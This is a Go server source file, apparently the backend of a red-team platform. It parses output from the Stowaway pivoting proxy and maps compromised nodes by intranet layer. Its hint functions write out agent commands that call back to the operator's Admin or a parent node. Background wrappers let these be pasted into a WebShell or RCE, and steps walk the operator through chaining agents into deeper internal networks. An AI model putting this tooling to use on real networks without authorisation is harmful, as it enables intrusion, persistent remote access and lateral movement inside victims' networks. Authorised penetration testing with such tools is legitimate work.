package server

import (
	"fmt"
	"net"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// ---------------------------------------------------------------------------
// 节点结构与控制台输出解析
// ---------------------------------------------------------------------------

type stowawayNode struct {
	ID         int    `json:"id"`
	ParentID   int    `json:"parent_id"` // -1 表示父节点是 Admin
	Layer      int    `json:"layer"`     // 1 = 第一层内网，2 = 第二层内网 ...
	LayerLabel string `json:"layer_label"`
	IP         string `json:"ip"`
	Host       string `json:"host"`
	Hostname   string `json:"hostname"`
	User       string `json:"user"`
	Memo       string `json:"memo"`
	Online     bool   `json:"online"`
	Children   []int  `json:"children"`
}

type stowawayDetailEntry struct {
	ID       int
	IP       string
	Hostname string
	User     string
	Memo     string
}

var (
	stowawayDetailRe = regexp.MustCompile(`^Node\[(\d+)\] -> IP: (\S+)\s+Hostname: (.*?)\s+User: (.*)$`)
	stowawayMemoRe   = regexp.MustCompile(`^Memo:\s?(.*)$`)
	stowawayTopoHead = regexp.MustCompile(`^Node\[(\d+)\]'s children ->$`)
	stowawayNodeIDRe = regexp.MustCompile(`^Node\[(\d+)\]$`)
)

func parseStowawayDetail(lines []string) []stowawayDetailEntry {
	var out []stowawayDetailEntry
	idxByID := map[int]int{}
	for _, raw := range lines {
		line := strings.TrimSpace(raw)
		if line == "" {
			continue
		}
		if m := stowawayDetailRe.FindStringSubmatch(line); m != nil {
			id, _ := strconv.Atoi(m[1])
			e := stowawayDetailEntry{ID: id, IP: strings.TrimSpace(m[2]), Hostname: strings.TrimSpace(m[3]), User: strings.TrimSpace(m[4])}
			if idx, ok := idxByID[id]; ok {
				out[idx] = e
			} else {
				idxByID[id] = len(out)
				out = append(out, e)
			}
			continue
		}
		if m := stowawayMemoRe.FindStringSubmatch(line); m != nil && len(out) > 0 {
			// Memo 紧跟在对应的 Node 行之后。
			out[len(out)-1].Memo = strings.TrimSpace(m[1])
		}
	}
	return out
}

// parseStowawayTopo 解析 `topo` 输出，返回 父节点ID -> 子节点ID 列表。
func parseStowawayTopo(lines []string) map[int][]int {
	children := map[int][]int{}
	cur := -1
	for _, raw := range lines {
		line := strings.TrimSpace(raw)
		if line == "" {
			cur = -1
			continue
		}
		if m := stowawayTopoHead.FindStringSubmatch(line); m != nil {
			id, _ := strconv.Atoi(m[1])
			cur = id
			if _, ok := children[id]; !ok {
				children[id] = []int{}
			}
			continue
		}
		if cur >= 0 {
			if m := stowawayNodeIDRe.FindStringSubmatch(line); m != nil {
				child, _ := strconv.Atoi(m[1])
				children[cur] = append(children[cur], child)
			}
		}
	}
	return children
}

func stowawayLayerLabel(layer int) string {
	if layer <= 0 {
		return "Admin"
	}
	return fmt.Sprintf("第 %d 层内网", layer)
}

func stowawayHostFromAddr(addr string) string {
	addr = strings.TrimSpace(addr)
	if addr == "" {
		return ""
	}
	if host, _, err := net.SplitHostPort(addr); err == nil {
		return host
	}
	return addr
}

// buildStowawayNodes 合并 detail 与 topo 输出，计算父子关系和内网层数。
func buildStowawayNodes(details []stowawayDetailEntry, topoChildren map[int][]int) []stowawayNode {
	byID := map[int]*stowawayNode{}
	ensure := func(id int) *stowawayNode {
		n, ok := byID[id]
		if !ok {
			n = &stowawayNode{ID: id, ParentID: -1, Online: true, Children: []int{}}
			byID[id] = n
		}
		return n
	}
	for _, d := range details {
		n := ensure(d.ID)
		n.IP = d.IP
		n.Host = stowawayHostFromAddr(d.IP)
		n.Hostname = d.Hostname
		n.User = d.User
		n.Memo = d.Memo
		n.Online = true
	}
	// topo 中出现的节点也纳入。
	for parent, kids := range topoChildren {
		ensure(parent)
		for _, kid := range kids {
			ensure(kid)
		}
	}
	// 根据 topo 设置父子关系。
	parentOf := map[int]int{}
	for parent, kids := range topoChildren {
		for _, kid := range kids {
			if kid == parent {
				continue
			}
			if _, exists := byID[kid]; !exists {
				continue
			}
			parentOf[kid] = parent
		}
	}
	for id, n := range byID {
		if p, ok := parentOf[id]; ok {
			if _, exists := byID[p]; exists {
				n.ParentID = p
				continue
			}
		}
		n.ParentID = -1
	}
	// 计算层数：Admin 为第 0 层，直接连接 Admin 的节点为第 1 层内网。
	layerMemo := map[int]int{}
	var resolveLayer func(id int, seen map[int]bool) int
	resolveLayer = func(id int, seen map[int]bool) int {
		if l, ok := layerMemo[id]; ok {
			return l
		}
		if seen[id] {
			return 1
		}
		seen[id] = true
		n := byID[id]
		layer := 1
		if n.ParentID >= 0 {
			if _, ok := byID[n.ParentID]; ok {
				layer = resolveLayer(n.ParentID, seen) + 1
			}
		}
		layerMemo[id] = layer
		return layer
	}
	ids := make([]int, 0, len(byID))
	for id := range byID {
		ids = append(ids, id)
	}
	sort.Ints(ids)
	for _, id := range ids {
		n := byID[id]
		n.Layer = resolveLayer(id, map[int]bool{})
		n.LayerLabel = stowawayLayerLabel(n.Layer)
		n.Children = []int{}
	}
	for _, id := range ids {
		n := byID[id]
		if n.ParentID >= 0 {
			if p, ok := byID[n.ParentID]; ok {
				p.Children = append(p.Children, id)
			}
		}
	}
	for _, id := range ids {
		sort.Ints(byID[id].Children)
	}
	out := make([]stowawayNode, 0, len(ids))
	for _, id := range ids {
		out = append(out, *byID[id])
	}
	return out
}

// ---------------------------------------------------------------------------
// 命令提示（按内网层数生成 Agent 启动命令与 Admin 操作步骤）
// ---------------------------------------------------------------------------

type stowawayHintRequest struct {
	Asset      string `json:"asset"`
	NodeID     *int   `json:"node_id"`
	NodeHost   string `json:"node_host"`
	ListenPort int    `json:"listen_port"`
	// AgentPath 可选：Agent 在目标主机上的实际保存路径/文件名（如 /tmp/stowaway_agent）。
	// 省略时使用 ./<资产名>（Windows 为 .\<资产名>），便于复用已提前下载/上传的 Agent。
	AgentPath string `json:"agent_path"`
}

type stowawayHintStep struct {
	Title   string `json:"title"`
	Command string `json:"command"`
}

type stowawayHint struct {
	Layer             int                `json:"layer"`
	LayerLabel        string             `json:"layer_label"`
	Asset             string             `json:"asset"`
	AssetLabel        string             `json:"asset_label"`
	AssetFilename     string             `json:"asset_filename"`
	AgentPath         string             `json:"agent_path"`
	DownloadURL       string             `json:"download_url"`
	AdminSteps        []stowawayHintStep `json:"admin_steps"`
	AgentCommand      string             `json:"agent_command"`
	BackgroundCommand string             `json:"background_command"`
	Notes             []string           `json:"notes"`
}

func stowawayFindAgentAsset(name string) (stowawayAsset, error) {
	name = strings.TrimSpace(name)
	if name == "" {
		name = "linux_x64_agent"
	}
	for _, a := range stowawayAssets() {
		if a.Name == name {
			if a.Role != "agent" {
				return stowawayAsset{}, fmt.Errorf("%s 不是 Agent 程序，请选择 agent 资产", name)
			}
			return a, nil
		}
	}
	return stowawayAsset{}, fmt.Errorf("未找到 Agent 资产: %s", name)
}

func stowawayAgentBinaryDisplay(asset stowawayAsset) string {
	if asset.OS == "windows" {
		return ".\\" + asset.Name
	}
	return "./" + asset.Name
}

// stowawayNormalizeAgentPath 解析命令中使用的 Agent 可执行文件路径：
// 留空使用资产默认相对路径；自定义路径与远程路径同样禁止空白/控制字符，
// 避免生成的命令在目标 shell 中被拆分成多个参数。
func stowawayNormalizeAgentPath(raw string, asset stowawayAsset) (string, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return stowawayAgentBinaryDisplay(asset), nil
	}
	return validateStowawayRemotePath("Agent 路径", raw)
}

func stowawayJoinHostPort(host string, port int) string {
	if strings.HasPrefix(host, "<") {
		return host + ":" + strconv.Itoa(port)
	}
	if ip := net.ParseIP(host); ip != nil && strings.Contains(host, ":") {
		return net.JoinHostPort(host, strconv.Itoa(port))
	}
	return host + ":" + strconv.Itoa(port)
}

// stowawayAgentCommand 生成 Agent 启动命令。
func stowawayAgentCommand(cfg stowawayConfig, agentPath, target string) string {
	cfg = normalizeStowawayConfig(cfg)
	parts := []string{agentPath, "-c", target}
	if cfg.Secret != "" {
		parts = append(parts, "-s", cfg.Secret)
	}
	if cfg.Protocol == "ws" || cfg.Protocol == "http" {
		parts = append(parts, "--up", cfg.Protocol)
	}
	if cfg.TLS {
		parts = append(parts, "--tls-enable")
	}
	if cfg.Domain != "" {
		parts = append(parts, "--domain", cfg.Domain)
	}
	// 主动连接模式默认开启自动重连：Agent 在 Admin 暂时未就绪/网络抖动时持续重试，
	// 避免前台进程直接退出导致节点长时间不上线。
	parts = append(parts, "--reconnect", "5")
	return strings.Join(parts, " ")
}

// stowawayAgentBackgroundCommand 生成可直接粘贴到 WebShell / RCE 命令执行中的后台运行命令：
// Linux/FreeBSD 使用 nohup 并重定向 stdin/stdout/stderr；Windows 使用 cmd start /b 并重定向到 nul。
// 常驻 Agent 若在前台执行会阻塞 WebShell 的 HTTP 请求，最终触发客户端超时并占满/打断 WebShell 会话。
func stowawayAgentBackgroundCommand(asset stowawayAsset, agentCommand string) string {
	if asset.OS == "windows" {
		return `cmd /c start "" /b ` + agentCommand + ` >nul 2>&1`
	}
	return "nohup " + agentCommand + " >/tmp/stowaway-agent.log 2>&1 </dev/null &"
}

func stowawayProtocolNotes(cfg stowawayConfig) []string {
	cfg = normalizeStowawayConfig(cfg)
	var notes []string
	if cfg.Protocol == "ws" || cfg.Protocol == "http" {
		notes = append(notes, fmt.Sprintf("Admin 下游协议为 %s，Agent 的 --up 必须同为 %s，否则无法通信", cfg.Protocol, cfg.Protocol))
	}
	if cfg.TLS {
		notes = append(notes, "已启用 TLS：所有节点（Admin 与 Agent）都必须携带 --tls-enable；TLS 模式下 AES 加密禁用，-s 仅用于节点认证与端口复用")
	}
	notes = append(notes, "Agent 默认断线不重连，可追加 --reconnect 10 实现每 10 秒自动重连")
	return notes
}

// stowawayBuildHint 根据目标 Agent 所处内网层数生成命令提示：
//   - 未指定 node_id：生成连回 Admin 的第一层内网 Agent 命令；
//   - 指定 node_id：生成挂在该节点下、属于下一层内网的 Agent 命令以及
//     Admin 控制台需要依次执行的监听步骤。
func stowawayBuildHint(cfg stowawayConfig, connectHost string, nodes []stowawayNode, req stowawayHintRequest) (stowawayHint, error) {
	cfg = normalizeStowawayConfig(cfg)
	asset, err := stowawayFindAgentAsset(req.Asset)
	if err != nil {
		return stowawayHint{}, err
	}
	agentPath, err := stowawayNormalizeAgentPath(req.AgentPath, asset)
	if err != nil {
		return stowawayHint{}, err
	}
	hint := stowawayHint{
		Asset:         asset.Name,
		AssetLabel:    asset.Label,
		AssetFilename: asset.Name,
		AgentPath:     agentPath,
		DownloadURL:   "/api/stowaway/assets/" + asset.Name,
		AdminSteps:    []stowawayHintStep{},
		Notes:         []string{},
	}
	if req.NodeID == nil {
		connHost := strings.TrimSpace(connectHost)
		if connHost == "" {
			connHost = "127.0.0.1"
		}
		hint.Layer = 1
		hint.LayerLabel = stowawayLayerLabel(hint.Layer)
		port := cfg.ListenPort
		if port <= 0 {
			port = defaultStowawayPort
		}
		target := stowawayJoinHostPort(connHost, port)
		hint.AgentCommand = stowawayAgentCommand(cfg, agentPath, target)
		hint.BackgroundCommand = stowawayAgentBackgroundCommand(asset, hint.AgentCommand)
		hint.Notes = append(hint.Notes,
			fmt.Sprintf("将 %s 上传到第一层内网主机并执行（Linux/FreeBSD 需先 chmod +x）", asset.Name),
			fmt.Sprintf("命令按 Agent 在目标主机上的保存路径 %s 生成；若目标上已有该文件，直接执行命令即可", agentPath),
			"通过 WebShell / RCE / 命令执行启动请直接使用 background_command（后台运行并重定向输入输出）；不要在前台直接执行常驻 Agent，否则会阻塞 WebShell 请求导致超时、会话断开",
			"Admin 启动后等待该 Agent 回连；连接成功后节点图会自动出现它，并标记为第 1 层内网",
		)
		hint.Notes = append(hint.Notes, stowawayProtocolNotes(cfg)...)
		return hint, nil
	}

	nodeID := *req.NodeID
	var parent *stowawayNode
	for i := range nodes {
		if nodes[i].ID == nodeID {
			n := nodes[i]
			parent = &n
			break
		}
	}
	if parent == nil {
		return stowawayHint{}, fmt.Errorf("节点 %d 不存在或已离线", nodeID)
	}
	if req.ListenPort < 0 || req.ListenPort > 65535 {
		return stowawayHint{}, fmt.Errorf("监听端口必须在 1-65535 之间")
	}
	host := strings.TrimSpace(req.NodeHost)
	if host == "" {
		host = parent.Host
	}
	if host != "" {
		if err := validateStowawayHostToken("节点可达地址", host); err != nil {
			return stowawayHint{}, err
		}
	}
	hostDisplay := host
	if hostDisplay == "" {
		hostDisplay = "<节点可达IP>"
	}
	portDisplay := "<监听端口>"
	if req.ListenPort > 0 {
		portDisplay = strconv.Itoa(req.ListenPort)
	}
	target := hostDisplay + ":" + portDisplay
	if host != "" && net.ParseIP(host) != nil && strings.Contains(host, ":") {
		if req.ListenPort > 0 {
			target = net.JoinHostPort(host, portDisplay)
		} else {
			target = "[" + host + "]:" + portDisplay
		}
	}
	hint.Layer = parent.Layer + 1
	hint.LayerLabel = stowawayLayerLabel(hint.Layer)
	hint.AdminSteps = []stowawayHintStep{
		{Title: fmt.Sprintf("在 Admin 控制台选择父节点 #%d", parent.ID), Command: fmt.Sprintf("use %d", parent.ID)},
		{Title: "在当前节点开启被动监听", Command: "listen"},
		{Title: "选择模式 1（Normal passive）", Command: "1"},
		{Title: "输入监听地址/端口", Command: portDisplay},
	}
	hint.AgentCommand = stowawayAgentCommand(cfg, agentPath, target)
	hint.BackgroundCommand = stowawayAgentBackgroundCommand(asset, hint.AgentCommand)
	hint.Notes = append(hint.Notes,
		fmt.Sprintf("该 Agent 将作为 #%d 的子节点加入，处于第 %d 层内网", parent.ID, hint.Layer),
		"父节点监听端口必须能被下一层内网主机访问；也可在页面点击「让节点监听」自动执行上述 Admin 步骤",
		"通过 WebShell / RCE / 命令执行启动请直接使用 background_command（后台运行并重定向输入输出）；不要在前台直接执行常驻 Agent，否则会阻塞 WebShell 请求导致超时、会话断开",
		fmt.Sprintf("将 %s 上传到第 %d 层内网主机后执行该命令", asset.Name, hint.Layer),
		fmt.Sprintf("命令按 Agent 在目标主机上的保存路径 %s 生成；若目标上已有该文件，直接执行命令即可", agentPath),
	)
	hint.Notes = append(hint.Notes, stowawayProtocolNotes(cfg)...)
	return hint, nil
}

// ---------------------------------------------------------------------------
// status 命令输出解析
// ---------------------------------------------------------------------------

type stowawaySocksStatus struct {
	Running    bool   `json:"running"`
	ListenAddr string `json:"listen_addr"`
	Username   string `json:"username"`
	Password   string `json:"password"`
}

type stowawayForwardEntry struct {
	Index       int    `json:"index"`
	ListenAddr  string `json:"listen_addr"`
	RemoteAddr  string `json:"remote_addr"`
	ActiveConns int    `json:"active_conns"`
}

type stowawayBackwardEntry struct {
	Index       int `json:"index"`
	RemotePort  int `json:"remote_port"`
	LocalPort   int `json:"local_port"`
	ActiveConns int `json:"active_conns"`
}

type stowawayNodeStatus struct {
	Socks     stowawaySocksStatus     `json:"socks"`
	Forwards  []stowawayForwardEntry  `json:"forwards"`
	Backwards []stowawayBackwardEntry `json:"backwards"`
}

var (
	stowawaySocksLineRe    = regexp.MustCompile(`^ListenAddr:\s*(\S+)\s+Username:\s*(.*?)\s+Password:\s*(.*)$`)
	stowawayForwardLineRe  = regexp.MustCompile(`^\[(\d+)\]\s+Listening Addr:\s*(.*?)\s*,\s*Remote Addr:\s*(.*?)\s*,\s*Active Connnections:\s*(\d+)`)
	stowawayBackwardLineRe = regexp.MustCompile(`^\[(\d+)\]\s+Remote Port:\s*(\d+)\s*,\s*Local Port:\s*(\d+)\s*,\s*Active Connnections:\s*(\d+)`)
)

func stowawayCleanNull(v string) string {
	v = strings.TrimSpace(v)
	switch strings.ToLower(v) {
	case "<null>", "<nil>", "null":
		return ""
	}
	return v
}

func parseStowawayNodeStatus(lines []string) stowawayNodeStatus {
	st := stowawayNodeStatus{Forwards: []stowawayForwardEntry{}, Backwards: []stowawayBackwardEntry{}}
	section := ""
	for _, raw := range lines {
		line := strings.TrimSpace(raw)
		if line == "" {
			continue
		}
		switch line {
		case "Socks status:":
			section = "socks"
			continue
		case "Forward status:":
			section = "forward"
			continue
		case "Backward status:":
			section = "backward"
			continue
		}
		if strings.HasPrefix(line, "---") {
			continue
		}
		switch section {
		case "socks":
			if m := stowawaySocksLineRe.FindStringSubmatch(line); m != nil {
				st.Socks = stowawaySocksStatus{
					Running:    true,
					ListenAddr: strings.TrimSpace(m[1]),
					Username:   stowawayCleanNull(m[2]),
					Password:   stowawayCleanNull(m[3]),
				}
			}
		case "forward":
			if m := stowawayForwardLineRe.FindStringSubmatch(line); m != nil {
				idx, _ := strconv.Atoi(m[1])
				conns, _ := strconv.Atoi(m[4])
				st.Forwards = append(st.Forwards, stowawayForwardEntry{
					Index: idx, ListenAddr: strings.TrimSpace(m[2]), RemoteAddr: strings.TrimSpace(m[3]), ActiveConns: conns,
				})
			}
		case "backward":
			if m := stowawayBackwardLineRe.FindStringSubmatch(line); m != nil {
				idx, _ := strconv.Atoi(m[1])
				rport, _ := strconv.Atoi(m[2])
				lport, _ := strconv.Atoi(m[3])
				conns, _ := strconv.Atoi(m[4])
				st.Backwards = append(st.Backwards, stowawayBackwardEntry{
					Index: idx, RemotePort: rport, LocalPort: lport, ActiveConns: conns,
				})
			}
		}
	}
	return st
}
